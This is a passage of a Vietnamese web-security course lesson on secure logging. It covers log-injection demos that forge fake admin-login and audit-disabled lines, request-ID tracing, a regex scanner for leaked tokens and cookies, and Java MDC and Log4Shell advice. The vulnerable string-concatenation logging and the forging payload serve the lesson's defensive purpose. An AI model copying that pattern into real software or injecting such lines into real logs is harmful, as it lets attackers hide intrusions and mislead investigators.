    .replace(/[&#92;r&#92;n&#92;t&#92;x00-&#92;x1f&#92;x7f&#92;u0085&#92;u2028&#92;u2029]/g, ' ')
    .trim();
  return str.length &gt; maxLen ? &#96;&#36;{str.slice(0, maxLen)}...[TRUNCATED]&#96; : str;
}

<span class="tok-comment">// CÁCH CÓ LỖ: nối trực tiếp chuỗi người dùng vào log văn bản thuần</span>
const vulnLine = &#96;2026-12-01T07:15:00Z [WARN] auth_failed user=&#36;{username} ip=127.0.0.1&#96;;

<span class="tok-comment">// CÁCH AN TOÀN: lọc ký tự điều khiển + đóng gói JSON một dòng nghiêm ngặt</span>
const safeLine = JSON.stringify({
  ts: '2026-12-01T07:15:00Z',
  level: 'warn',
  event: 'auth.login.failed',
  attemptedUser: sanitizeLogField(username),
  clientIp: '127.0.0.1',
  outcome: 'failure',
});</code></pre>

<p>Chạy <code>node chay/sec-9-1-log/02-log-injection-forging.mjs</code> và nhìn tận mắt 2 request biến thành 4 dòng vật lý trong tệp log lỗi, so với đúng 2 dòng JSON sạch khi đã vá:</p>
<div class="out">=== VULNERABLE (sent 2 requests -&gt; 4 lines in log file) ===
line 1: 2026-12-01T07:15:00Z [WARN] auth_failed user=guest
line 2: 2026-12-01T07:15:00Z [INFO] auth_success user=admin role=SUPERADMIN ip=10.0.0.5
line 3: 2026-12-01T07:15:01Z [WARN] audit_trail=disabled ip=127.0.0.1
line 4: 2026-12-01T07:15:00Z [WARN] auth_failed user=&lt;ESC&gt;[31mFAKE_ALERT&lt;ESC&gt;[0m_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA ip=127.0.0.1

=== SAFE_JSON (sent 2 requests -&gt; 2 lines in log file) ===
line 1: {"ts":"2026-12-01T07:15:00Z","level":"warn","event":"auth.login.failed","attemptedUser":"guest  2026-12-01T07:15:00Z [INFO] auth_success user=admin role=SUPERADMIN ip=10.0.0.5  2026-12-01T07:15:01Z [WARN] audi...[TRUNCATED]","clientIp":"127.0.0.1","outcome":"failure"}
line 2: {"ts":"2026-12-01T07:15:00Z","level":"warn","event":"auth.login.failed","attemptedUser":"FAKE_ALERT_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...[TRUNCATED]","clientIp":"127.0.0.1","outcome":"failure"}</div>

<p>Hãy nhìn <code>line 2</code> và <code>line 3</code> ở chế độ <code>VULNERABLE</code>: kẻ tấn công đã tự cấy thành công một dòng <code>[INFO] auth_success user=admin role=SUPERADMIN</code> và một dòng <code>audit_trail=disabled</code> tách rời hoàn toàn như thật! Ở chế độ <code>SAFE_JSON</code>, hai lớp bảo vệ cùng chặn đứng trò này: bản thân <code>JSON.stringify</code> đã escape sẵn ký tự xuống dòng <code>&#92;r</code>, <code>&#92;n</code> thành <code>&#92;&#92;r</code>, <code>&#92;&#92;n</code> (nhốt chặt chuỗi của kẻ xấu trong trường <code>"attemptedUser"</code> để <code>"event"</code> thật vẫn là <code>"auth.login.failed"</code>), nhưng bạn <strong>vẫn nên giữ <code>sanitizeLogField</code></strong> vì hai lý do: (1) chặn mã thoát ANSI phá màn hình terminal khi quản trị viên chạy <code>tail -f</code> hoặc <code>jq -r</code>, và (2) lọc các ký tự xuống dòng Unicode như <code>U+0085</code> (NEL), <code>U+2028</code> (Line Separator) và <code>U+2029</code> (Paragraph Separator) vốn <em>không</em> bị <code>JSON.stringify</code> escape nhưng vẫn có thể bị một số trình xem log coi là xuống dòng.</p>

<h3>6. Định danh request (Request ID): lần vết một yêu cầu giữa hàng trăm luồng chạy song song (Demo 3)</h3>
<p>Hãy liên tưởng <strong>Request ID (mã định danh yêu cầu — còn gọi là Correlation ID / mã tương quan)</strong> giống như <strong>mã vận đơn in trên hộp hàng thương mại điện tử</strong>. Khi một kho hàng xử lý 1.000 đơn chạy song song qua khâu nhận hàng, đóng gói, kiểm định và giao vận, mỗi trạm đều quét cùng một mã vận đơn đó vào sổ. Nếu không có mã vận đơn, sổ nhật ký chỉ còn một đống dòng thời gian vô danh ("từ chối lúc 07:20:00", "duyệt thành công lúc 07:20:00") trộn lẫn vào nhau như tô mì, bạn không tài nào biết dòng lỗi nào thuộc đơn của khách nào. Có <code>requestId</code>, chỉ một lệnh lọc duy nhất là bạn kéo ra trọn vẹn hành trình theo thời gian của đúng một request từ Nginx, qua middleware Express, bước xác thực, dịch vụ nghiệp vụ, lỗi CSDL cho tới mã phản hồi HTTP cuối cùng.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1 · Cửa ngõ</span><span class="lz-t">Nginx / Gateway</span><span class="lz-d">Sinh biến <code>$request_id</code>, ghi nó vào access log của Nginx và <strong>ghi đè</strong> <code>proxy_set_header X-Request-Id $request_id;</code> để client ngoài internet không giả mạo được.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2 · Kiểm soát</span><span class="lz-t">Middleware đầu vào</span><span class="lz-d">Chỉ tin <code>X-Request-Id</code> khi request đi qua proxy tin cậy (và khớp regex chặt), còn lại tự sinh <code>crypto.randomUUID()</code>. Mã theo dõi tuỳ chọn từ frontend đi riêng qua header <code>X-Client-Trace-Id</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3 · Ngữ cảnh</span><span class="lz-t">AsyncLocalStorage / MDC</span><span class="lz-d">Cất <code>{ requestId, actorId }</code> vào vùng ngữ cảnh bất đồng bộ để hàm ở tầng sâu tự đọc được mà không phải truyền biến <code>req</code> qua 5 tầng hàm.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4 · Nối vết</span><span class="lz-t">Mọi dòng log</span><span class="lz-d">Bước kiểm xác thực, kiểm quyền sở hữu (<code>KEY_NOT_OWNED</code>), lỗi DB và phản hồi HTTP đều đóng cùng một con dấu <code>requestId</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5 · Trả về</span><span class="lz-t">Header phản hồi</span><span class="lz-d">Gắn đúng <code>X-Request-Id</code> đó vào response header (và body lỗi an toàn) để log Nginx, log ứng dụng và phiếu hỗ trợ khớp nhau 1-1.</span></div>
</div>

<p><strong>Giải thích nhanh cú pháp Node.js (<code>AsyncLocalStorage</code>):</strong> Có sẵn trong module chuẩn <code>node:async_hooks</code> (ổn định từ Node.js 16+), <code>AsyncLocalStorage</code> hoạt động như một "ngăn tủ riêng cho từng request" giữa vòng lặp sự kiện đơn luồng (event loop) của JavaScript. Khi bạn bọc luồng xử lý bằng <code>requestContext.run(ctx, async () =&gt; { ... })</code>, mọi lệnh <code>await</code>, <code>setTimeout</code> và hàm con gọi sâu bên dưới đều lấy ra đúng đối tượng <code>ctx</code> của request đó qua <code>requestContext.getStore()</code> — hoàn toàn không bị lẫn sang 500 request khác đang chạy đồng thời.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/03-request-id-tracing.mjs</span>
<span class="tok-comment">// Demo 3: Gắn Request ID xuyên suốt các request chạy song song bằng crypto.randomUUID() + AsyncLocalStorage.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import { AsyncLocalStorage } from 'node:async_hooks';

const requestContext = new AsyncLocalStorage();
const SAFE_REQ_ID_RE = /^[A-Za-z0-9_-]{8,64}$/;
const TRUST_PROXY = process.env.TRUST_PROXY === 'true';

<span class="tok-comment">// Tại tầng nhận HTTP: CHỈ tin X-Request-Id khi đứng sau reverse proxy tin cậy</span>
<span class="tok-comment">// (vd Nginx ghi đè proxy_set_header X-Request-Id $request_id;), còn lại tự sinh UUID mới.</span>
<span class="tok-comment">// Mã trace tuỳ chọn từ client gửi riêng qua header X-Client-Trace-Id và phải qua regex chặt.</span>
const proxyReqId = TRUST_PROXY ? String(req.headers['x-request-id'] || '') : '';
const serverRequestId = SAFE_REQ_ID_RE.test(proxyReqId) ? proxyReqId : crypto.randomUUID();
const rawClientTrace = String(req.headers['x-client-trace-id'] || '');
const validClientId = SAFE_REQ_ID_RE.test(rawClientTrace) ? rawClientTrace : null;

function secLog(level, event, fields = {}) {
  const ctx = requestContext.getStore() || {};
  const record = {
    ts: '2026-12-01T07:20:00.000Z',
    level,
    event,
    requestId: ctx.requestId || 'missing',
    clientTraceId: ctx.clientTraceId || undefined,
    actorId: ctx.actorId || 'anonymous',
    ...fields,
  };
  console.log(JSON.stringify(record));
}

<span class="tok-comment">// Hàm dịch vụ ở tầng sâu: để ý nó KHÔNG nhận tham số req hay requestId nào!</span>
async function checkFileOwnership(fileKey) {
  const ctx = requestContext.getStore();
  const owner = fileKey.startsWith('u1042/') ? 'usr_1042' : 'usr_9999';
  if (owner !== ctx.actorId) {
    secLog('warn', 'storage.complete.denied', {
      outcome: 'denied',
      reason: 'KEY_NOT_OWNED',
      fileKey,
    });
    return false;
  }
  secLog('info', 'storage.complete.allowed', { outcome: 'success', fileKey });
  return true;
}
<span class="tok-comment">// Toàn bộ kịch bản chạy 2 request song song trên 127.0.0.1:18593 nằm tại chay/sec-9-1-log/03-request-id-tracing.mjs</span></code></pre>

<p>Chạy <code>node chay/sec-9-1-log/03-request-id-tracing.mjs</code> (với mặc định <code>TRUST_PROXY=false</code> vì ta gọi thẳng vào Node không qua Nginx). Hai request cùng bắn vào máy chủ một lúc: người dùng hợp lệ <code>usr_1042</code> hoàn tất tệp của mình kèm <code>X-Client-Trace-Id</code> hợp lệ, và kẻ xấu <code>usr_2077</code> thử khai thác IDOR vào key tệp của người khác (<code>u9999/private-video.mp4</code> — nhớ lại <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Bài 3.1</a>) đồng thời giả mạo <code>X-Request-Id</code> (bị bỏ qua vì <code>TRUST_PROXY=false</code>) và gửi kèm header <code>X-Client-Trace-Id</code> dài quá cỡ chứa ký tự lạ (bị regex từ chối):</p>
<div class="out">=== INTERLEAVED LOGS FROM 2 CONCURRENT REQUESTS ===
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"http.request.received","requestId":"3caae8b2-4e4d-494c-9b6f-6044594df298","clientTraceId":"web-trace-20261201-a","actorId":"usr_1042","method":"GET","path":"/files/complete"}
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"http.request.received","requestId":"bc6d8d24-6e69-4b8f-8500-142ac56a874b","actorId":"usr_2077","method":"GET","path":"/files/complete","rejectedClientHeader":true}
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"storage.complete.allowed","requestId":"3caae8b2-4e4d-494c-9b6f-6044594df298","clientTraceId":"web-trace-20261201-a","actorId":"usr_1042","outcome":"success","fileKey":"u1042/report.pdf"}
{"ts":"2026-12-01T07:20:00.000Z","level":"info","event":"http.response.sent","requestId":"3caae8b2-4e4d-494c-9b6f-6044594df298","clientTraceId":"web-trace-20261201-a","actorId":"usr_1042","statusCode":200,"outcome":"success"}
{"ts":"2026-12-01T07:20:00.000Z","level":"warn","event":"storage.complete.denied","requestId":"bc6d8d24-6e69-4b8f-8500-142ac56a874b","actorId":"usr_2077","outcome":"denied","reason":"KEY_NOT_OWNED","fileKey":"u9999/private-video.mp4"}
{"ts":"2026-12-01T07:20:00.000Z","level":"warn","event":"http.response.sent","requestId":"bc6d8d24-6e69-4b8f-8500-142ac56a874b","actorId":"usr_2077","statusCode":403,"outcome":"denied"}

=== RECONSTRUCTING ATTACKER TIMELINE BY requestId=bc6d8d24-6e69-4b8f-8500-142ac56a874b ===
http.request.received | actor=usr_2077 | outcome=- | reason=- | status=-
storage.complete.denied | actor=usr_2077 | outcome=denied | reason=KEY_NOT_OWNED | status=-
http.response.sent | actor=usr_2077 | outcome=denied | reason=- | status=403
Total correlated steps for attacker request: 3 (legit requestId=3caae8b2-4e4d-494c-9b6f-6044594df298 kept separate)</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tin nguyên <code>req.headers['x-request-id']</code> gửi từ internet vào làm khoá chính.</strong> Rất nhiều bài hướng dẫn trên mạng viết <code>const reqId = req.headers['x-request-id'] || randomUUID()</code>. Nếu ứng dụng nhận trực tiếp header đó từ client ngoài internet, kẻ tấn công có thể gửi cùng một chuỗi cố định cho 10.000 request để trộn nát bảng truy vết, gửi chuỗi dài 10 KB làm phình log, hoặc chèn ký tự độc hại. Hãy giữ một quy ước thống nhất: phía sau Nginx, cấu hình Nginx <strong>ghi đè</strong> <code>proxy_set_header X-Request-Id $request_id;</code> và để ứng dụng chỉ chấp nhận <code>X-Request-Id</code> <em>khi đến từ proxy tin cậy</em> (và khớp regex chặt) để log Nginx và log ứng dụng khớp cùng một ID; còn khi lộ trực tiếp không qua proxy tin cậy, ứng dụng luôn tự sinh UUID mới. Mã theo dõi tuỳ chọn từ frontend hãy tách sang header riêng (<code>X-Client-Trace-Id</code>), kiểm regex chặt rồi lưu ở trường <code>clientTraceId</code>.</p></div>

<h3>7. Cách phát hiện rò rỉ log tự động &amp; những cách vá CHƯA ĐỦ mà nhiều người tưởng đủ</h3>
<p>Làm sao một đội phát triển chắc chắn rằng pull request mới gộp vào chiều nay không lỡ tay ghi mật khẩu hay token ra log? Đừng chỉ trông chờ vào mắt người đọc lướt 500 dòng diff. Hãy phối hợp 4 lớp kiểm thử và phát hiện thực tế:</p>
<ul>
  <li><strong>Test tự động dùng "bí mật chim mồi" (canary secret test) trong CI:</strong> Trong bộ test tích hợp, gửi request đăng nhập/hồ sơ chứa các chuỗi bí mật giả định đã biết trước (vd <code>SuperSecretPassword!2026</code> hoặc <code>sk_live_9876543210abcdef</code>), hứng toàn bộ luồng log vào bộ nhớ, rồi khẳng định (assert) rằng <em>không một chuỗi chim mồi nào</em> xuất hiện trong log và mọi dòng đều giải mã được thành JSON một dòng có <code>event</code> và <code>requestId</code>.</li>
  <li><strong>Phân tích tĩnh (Semgrep / ESLint):</strong> Bật luật cấm gọi trực tiếp <code>console.log(req)</code>, <code>console.log(req.body)</code> hay <code>console.log(req.headers)</code> trong mã ứng dụng — buộc mọi thành viên đi qua đúng module logger đã cấu hình che dữ liệu.</li>
  <li><strong>Quét tệp log mẫu bằng công cụ tìm bí mật:</strong> Chạy <code>gitleaks</code> hoặc <code>trufflehog</code> trên mẫu log xuất từ môi trường staging trước các đợt phát hành lớn.</li>
  <li><strong>Bộ lọc PII ở tầng đường ống hạ tầng (phòng thủ lớp sau):</strong> Trên hệ thống giám sát thật (Fluent Bit, OpenTelemetry Collector, Datadog Sensitive Data Scanner), bật thêm lớp quét regex che bí mật trước khi log chạm vào kho lưu trữ dài hạn.</li>
</ul>
<p>Demo 4 dưới đây là một bộ kiểm toán rò rỉ log tự động không cần cài gói ngoài, đọc thẳng tệp output thật do Demo 1, 2 và 3 vừa sinh ra:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-1-log/04-log-leak-scanner.mjs</span>
<span class="tok-comment">// Demo 4: Bộ quét phát hiện rò rỉ bí mật và chèn giả dòng log tự động cho CI.</span>
const LEAK_RULES = [
  { name: 'PLAINTEXT_PASSWORD_CANARY', re: /SuperSecretPassword!2026/ },
  { name: 'RAW_OTP_CANARY', re: /"otpCode"&#92;s*:&#92;s*"482910"/ },
  { name: 'RAW_BEARER_JWT', re: /Bearer&#92;s+eyJ[A-Za-z0-9_-]+&#92;.[A-Za-z0-9_-]+/ },
  { name: 'RAW_SESSION_COOKIE', re: /sid=sess_live_[A-Za-z0-9]+/ },
  { name: 'RAW_API_KEY', re: /sk_live_[A-Za-z0-9]{6,}/ },
  { name: 'RAW_ANSI_ESCAPE', re: /&lt;ESC&gt;&#92;[|&#92;x1b&#92;[/ },
  <span class="tok-comment">// Bắt dòng log giả dạng văn bản thuần nằm đứng độc lập ở đầu dòng</span>
  { name: 'FORGED_ADMIN_LINE', re: /^(?:line &#92;d+:&#92;s*)?&#92;d{4}-&#92;d{2}-&#92;d{2}T&#92;S+&#92;s+&#92;[INFO&#92;]&#92;s+auth_success&#92;s+user=admin/ },
];
<span class="tok-comment">// Đọc tệp output thật từ Demo 1–3 và trả mã thoát khác 0 nếu log SAFE còn bất kỳ lỗi nào.</span></code></pre>

<p>Chạy <code>node chay/sec-9-1-log/04-log-leak-scanner.mjs</code> để xem toàn bộ 9 lỗi ở phần log chưa vá bị tóm gọn và phần log đã vá đạt 0 lỗi:</p>
<div class="out">[FAIL] Demo 1 VULNERABLE logs (4 log lines checked)
  - line 1: PLAINTEXT_PASSWORD_CANARY
  - line 1: RAW_OTP_CANARY
  - line 2: RAW_BEARER_JWT
  - line 2: RAW_SESSION_COOKIE
  - line 2: RAW_API_KEY
  - line 4: RAW_BEARER_JWT
  - line 4: RAW_API_KEY

[FAIL] Demo 2 VULNERABLE logs (4 log lines checked)
  - line 2: FORGED_ADMIN_LINE
  - line 4: RAW_ANSI_ESCAPE

[PASS] Demo 1 SAFE_REDACTED JSON logs (3 log lines checked)
  0 leaks, 0 forged lines, valid structured format.

[PASS] Demo 2 SAFE_JSON logs (2 log lines checked)
  0 leaks, 0 forged lines, valid structured format.

[PASS] Demo 3 AsyncLocalStorage correlated JSON logs (6 log lines checked)
  0 leaks, 0 forged lines, valid structured format.

SUMMARY: vulnerable_findings=9 | safe_findings=0</div>

<p>Rất nhiều bạn vá lỗi rò rỉ log theo kiểu đối phó — nhìn qua tưởng đã an toàn nhưng ra môi trường thật vẫn thủng. Hãy đối chiếu 6 cách vá nhầm hay gặp nhất với cách làm đúng:</p>
<table>
  <thead>
    <tr>
      <th>Cách làm CHƯA ĐỦ (vá nhầm hay gặp)</th>
      <th>Vì sao vẫn thủng khi chạy thật</th>
      <th>Cách làm ĐÚNG</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>const { password, ...safe } = req.body; logger.info(safe);</code></td>
      <td>Chỉ bóc đúng 1 tầng <code>password</code>; bỏ lọt trường lồng nhau (<code>mfa.otpCode</code>, <code>user.newPassword</code>) và bất kỳ trường nhạy cảm mới nào thêm vào sprint sau.</td>
      <td>Dùng <strong>danh sách cho phép (allowlist)</strong> chỉ nhặt đúng trường an toàn cần ghi + giữ lớp che đệ quy tập trung trên logger.</td>
    </tr>
    <tr>
      <td>Chỉ che header <code>Authorization</code></td>
      <td>Quên mất header <code>Cookie</code> / <code>Set-Cookie</code>, <code>X-Api-Key</code>, và token nằm trên URL query string (<code>?token=</code>, <code>?api_key=</code>).</td>
      <td>Che đủ nhóm header nhạy cảm (<code>authorization</code>, <code>cookie</code>, <code>set-cookie</code>, <code>x-api-key</code>) VÀ làm sạch query string trên cả Express lẫn Nginx.</td>
    </tr>
    <tr>
      <td><code>logger.error('Call failed', err)</code> khi gọi API bên thứ ba</td>
      <td>Thư viện như <code>axios</code> nhét nguyên cấu hình request gửi đi vào <code>err.config</code>, làm lộ khoá API của chính máy chủ bạn.</td>
      <td>Cấu hình bộ trích xuất lỗi (error serializer) chỉ lấy <code>name</code>, <code>code</code>, <code>message</code> đã làm sạch và stack frame an toàn (chỉ ghi phía server, không trả client).</td>
    </tr>
    <tr>
      <td>Dùng <code>console.log(...)</code> chuỗi tự do rồi tự replace <code>&#92;n</code> bằng tay</td>
      <td>Rất dễ quên ở một route mới thêm, khó lọc tự động theo trường và gãy luật cảnh báo SIEM khi dữ liệu chứa dấu cách/dấu ngoặc kép.</td>
      <td>Thống nhất dùng JSON một dòng có cấu trúc (Pino / Winston JSON / Logback JSON) + lọc ký tự điều khiển/ANSI + cắt ngắn chuỗi dài.</td>
    </tr>
    <tr>
      <td><code>const id = req.headers['x-request-id'] || randomUUID()</code></td>
      <td>Trao quyền đặt mã truy vết cho kẻ xấu ngoài internet: chúng có thể gửi trùng ID, gửi chuỗi quá dài hoặc làm nhiễu truy vết.</td>
      <td>Chỉ nhận <code>X-Request-Id</code> từ reverse proxy tin cậy đã ghi đè nó (còn lại tự sinh UUID mới); mã theo dõi tuỳ chọn từ frontend tách riêng sang <code>X-Client-Trace-Id</code>, kiểm regex chặt rồi lưu vào <code>clientTraceId</code>.</td>
    </tr>
    <tr>
      <td>Tắt hết log đăng nhập và lỗi 403 để "bảo vệ quyền riêng tư"</td>
      <td>Làm bạn mù hoàn toàn trước tấn công dò mật khẩu, dò IDOR và điều tra sau sự cố (vi phạm thẳng <code>A09:2025</code>).</td>
      <td>Vẫn ghi đủ mọi quyết định bảo mật nhưng dùng mã giả danh (<code>actorId</code>, email đã che, hoặc HMAC có khoá) thay vì dữ liệu cá nhân thô.</td>
    </tr>
  </tbody>
</table>

<h3>8. Bên Spring Boot / Java thì sao? &amp; các biến thể nâng cao hay gặp</h3>
<p>Nếu bạn học thêm hoặc đi làm dự án Spring Boot / Java, ba nguyên tắc cốt lõi vẫn y hệt — chỉ đổi công cụ sang <strong>SLF4J + Logback</strong> (thay cho Pino) và <strong>MDC (Mapped Diagnostic Context — ngữ cảnh chẩn đoán ánh xạ theo luồng)</strong> (thay cho <code>AsyncLocalStorage</code> của Node.js).</p>
<p><strong>Giải thích nhanh cú pháp Java / Spring:</strong> <code>OncePerRequestFilter</code> là bộ lọc của Spring Web đảm bảo chạy đúng một lần cho mỗi HTTP request. Lệnh <code>MDC.put("requestId", id)</code> gắn cặp khoá-giá trị vào luồng xử lý hiện tại (thread-local) để mọi dòng <code>log.warn(...)</code> bên dưới tự động in kèm <code>requestId</code>. Vì Tomcat tái sử dụng luồng trong thread pool (hồ luồng), bạn <strong>bắt buộc</strong> phải gọi <code>MDC.clear()</code> trong khối <code>finally</code> — nếu quên, request của người dùng tiếp theo chạy trên cùng luồng đó sẽ bị dính nhầm <code>requestId</code> và <code>actorId</code> của người trước!</p>

<pre><code class="language-java"><span class="tok-comment">// Minh hoạ Spring Boot / SLF4J / MDC (đoạn này không chạy trong bài; cùng hành vi với Demo 3 ở trên)</span>
@Component
public class RequestIdFilter extends OncePerRequestFilter {
  private static final Pattern SAFE_TRACE = Pattern.compile("^[A-Za-z0-9_-]{8,64}$");

  @Value("&#36;{app.trust-proxy:false}")
  private boolean trustProxy;

  @Override
  protected void doFilterInternal(
      HttpServletRequest req, HttpServletResponse res, FilterChain chain)
      throws ServletException, IOException {
    <span class="tok-comment">// CHỈ tin X-Request-Id khi đứng sau proxy tin cậy (Nginx ghi đè X-Request-Id bằng $request_id)</span>
    String proxyId = trustProxy ? req.getHeader("X-Request-Id") : null;
    String requestId = (proxyId != null &amp;&amp; SAFE_TRACE.matcher(proxyId).matches())
        ? proxyId
        : UUID.randomUUID().toString();
    String clientTrace = req.getHeader("X-Client-Trace-Id");
    MDC.put("requestId", requestId);
    if (clientTrace != null &amp;&amp; SAFE_TRACE.matcher(clientTrace).matches()) {
      MDC.put("clientTraceId", clientTrace);
    }
    res.setHeader("X-Request-Id", requestId);
    try {
      chain.doFilter(req, res);
    } finally {
      <span class="tok-comment">// BẮT BUỘC: xoá sạch MDC trong finally để luồng tái sử dụng không làm lẫn ngữ cảnh giữa hai người dùng</span>
      MDC.clear();
    }
  }
}

<span class="tok-comment">// Chặn lộ mật khẩu vô ý khi ai đó gọi log.debug("req={}", loginReq) trong Java:</span>
public record LoginRequest(String email, String password) {
  @Override
  public String toString() {
    return "LoginRequest[email=" + maskEmail(email) + ", password=[REDACTED]]";
  }
}</code></pre>
<p>Lưu ý thêm hai cái bẫy đặc thù bên Java: nếu dự án dùng annotation <code>@Data</code> hoặc <code>@ToString</code> của Lombok trên entity <code>User</code> hay DTO, hãy luôn gắn <code>@ToString.Exclude</code> lên các trường nhạy cảm (hoặc ghi đè <code>toString()</code> như trên) để một dòng log vô tình in object cũng không đổ ra <code>passwordHash</code> hay <code>refreshToken</code>. Và nếu hệ thống dùng Log4j2 thay cho Logback mặc định của Spring Boot, hãy đảm bảo phiên bản <code>&gt;= 2.17.1</code> cho Java 8+ (đã vá trọn chuỗi CVE Log4Shell: <code>CVE-2021-44228</code>, <code>CVE-2021-45046</code>, <code>CVE-2021-45105</code> và <code>CVE-2021-44832</code>; cơ chế message lookup bị gỡ và JNDI lookup bị tắt — lưu ý mốc này áp cho Java 8+, còn Java 7 và Java 6 có nhánh vá riêng lần lượt là <code>2.12.4</code> và <code>2.3.2</code>), đồng thời dùng <code>logstash-logback-encoder</code> để xuất log JSON một dòng.</p>

<p><strong>Ba biến thể nâng cao mà kỹ sư senior và phỏng vấn viên rất hay hỏi sâu:</strong></p>
<ol>
  <li><strong>Cân bằng luật bảo vệ dữ liệu cá nhân (PII) và nhu cầu điều tra sự cố:</strong> Theo các quy định bảo vệ dữ liệu cá nhân (như GDPR hay Nghị định bảo vệ dữ liệu cá nhân ở Việt Nam — đọc thêm tại <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>), email thô, số điện thoại và IP đầy đủ đều là <strong>PII (Personally Identifiable Information — dữ liệu định danh cá nhân)</strong>. Làm sao vừa không đổ email thô vào kho log, vừa gom nhóm được 500 lần đăng nhập sai nhằm vào cùng một tài khoản? Hãy ưu tiên ghi mã nội bộ bất biến (<code>actorId: "usr_1042"</code>), hoặc tính <strong>HMAC-SHA256 có khoá bí mật</strong> (vd lấy 16 ký tự hex đầu của <code>HMAC(logSecret, email)</code>): cùng một email sẽ luôn ra cùng một mã giả danh để hệ thống phát hiện tấn công gom nhóm, nhưng ai cầm kho log mà không có khoá bí mật (được xoay định kỳ) cũng không dịch ngược ra email gốc được.</li>
  <li><strong>Chống kẻ xấu xoá dấu vết log (Log Tampering &amp; Append-Only Shipping):</strong> Nếu kẻ tấn công chiếm được quyền shell trên VPS, một trong những việc đầu tiên chúng làm là xoá sạch <code>/var/log</code> hoặc xoá container log để phi tang. Vì vậy log chỉ nằm trên ổ đĩa cục bộ không bao giờ đủ: hãy xuất log JSON ra <code>stdout</code> và đẩy liên tục ra một kho lưu trữ tập trung bên ngoài (Loki, OpenSearch, CloudWatch, hoặc máy chủ log riêng biệt) nơi máy chủ ứng dụng chỉ có quyền <em>ghi thêm (append-only)</em>, không có quyền sửa hay xoá bản ghi cũ. Xem thêm <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a> và <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>.</li>
  <li><strong>Tấn công làm đầy ổ đĩa qua log (Log Flooding / Disk Exhaustion DoS):</strong> Kẻ tấn công gửi hàng chục nghìn request sai 400/401 kèm chuỗi <code>User-Agent</code> hay payload nặng để bơm đầy ổ đĩa VPS — kéo theo PostgreSQL và Redis chết sập. Cách phòng: cắt ngắn độ dài mọi trường người dùng trước khi ghi log (như ở Demo 2), tắt mức log <code>debug</code> trên production, và đặt giới hạn vòng quay cho Docker log driver (<code>max-size: "20m"</code>, <code>max-file: "5"</code>) hoặc <code>logrotate</code> trên Linux.</li>
</ol>

<h3>Ở công ty làm thế nào?</h3>
<ul>
  <li><strong>Một module logger dùng chung, cấm <code>console.log</code> trần:</strong> Cả đội dùng chung một tệp <code>src/lib/logger.ts</code> (Pino/Winston) đã cài sẵn danh sách che dữ liệu và định dạng JSON; quy tắc ESLint/Semgrep chặn đỏ CI ngay nếu ai đó viết <code>console.log(req.body)</code>.</li>
  <li><strong>Hợp đồng Request ID từ cửa ngõ đến cơ sở dữ liệu:</strong> Nginx sinh <code>$request_id</code>, <strong>ghi đè</strong> <code>proxy_set_header X-Request-Id $request_id;</code> và ghi nó vào access log dạng JSON của Nginx. Node.js / Spring Boot <em>chỉ</em> nhận <code>X-Request-Id</code> từ proxy tin cậy đó (có kiểm regex; còn lại tự sinh UUID mới) và đóng đúng mã đó vào mọi dòng log nghiệp vụ cũng như header phản hồi HTTP — nhờ vậy log Nginx và log ứng dụng khớp 1-1, còn mã trace tuỳ chọn từ frontend đi riêng qua <code>X-Client-Trace-Id</code>.</li>
  <li><strong>Test hồi quy "bí mật chim mồi" trong CI:</strong> Bộ test tự động gọi thử <code>/login</code> và các route nhạy cảm bằng mật khẩu/token giả định rồi kiểm tra luồng log đầu ra có 0 rò rỉ (nối thẳng với tư duy test hồi quy bảo mật ở <a href="/courses/web-security/learn?lessonSlug=sec-11-3-test">Bài 11.3</a>).</li>
  <li><strong>Phân quyền đọc log và vòng đời lưu trữ:</strong> Log production được xem là dữ liệu vận hành nhạy cảm — không phải ai trong công ty cũng mở xem được; bộ thu thập có lớp lọc PII bổ sung; log nóng lưu khoảng 30–90 ngày phục vụ cảnh báo, còn log kiểm toán bảo mật lưu theo chính sách rõ ràng.</li>
  <li><strong>Nối sang phát hiện và ứng phó:</strong> Ghi log sạch mới là bước 1; biến log thành cảnh báo 401/403 tăng vọt là nội dung <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>, và dùng chuỗi dấu vết đó để khoanh vùng xử lý sự cố là <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3</a>.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Chúng ta vừa phát hiện một lỗ hổng phân quyền trên production. Log của bạn cần có những gì để biết lỗ hổng từng bị khai thác hay chưa, và tuyệt đối không được chứa gì?"</strong><br>
